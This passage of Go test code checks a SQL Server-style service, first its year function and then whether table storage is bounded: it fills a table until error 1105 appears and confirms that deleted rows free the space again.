	if a := c.batch("select datepart(year, getdate())").String(); !strings.Contains(a, fmt.Sprint("[[", now)) {
		t.Errorf("the year: %s", a)
	}
}

func TestTablesAreBounded(t *testing.T) {
	c := dial(t)
	c.enter()
	c.batch("create table big(a varchar(max))")
	fill := "DECLARE @a varchar(max) = REPLICATE('a', 8000) SET @a=@a+@a+@a+@a+@a+@a+@a+@a "
	var a answer
	for range 30 {
		if a = c.batch(fill + "insert into big values (@a),(@a)"); len(a.errors) > 0 {
			break
		}
	}
	if len(a.errors) != 1 || !strings.HasPrefix(a.errors[0], "1105:") {
		t.Errorf("%v", a.errors)
	}
	c.batch("delete from big")
	if a = c.batch(fill + "insert into big values (@a)"); len(a.errors) > 0 {
		t.Errorf("what was deleted still counts: %v", a.errors)
	}
}
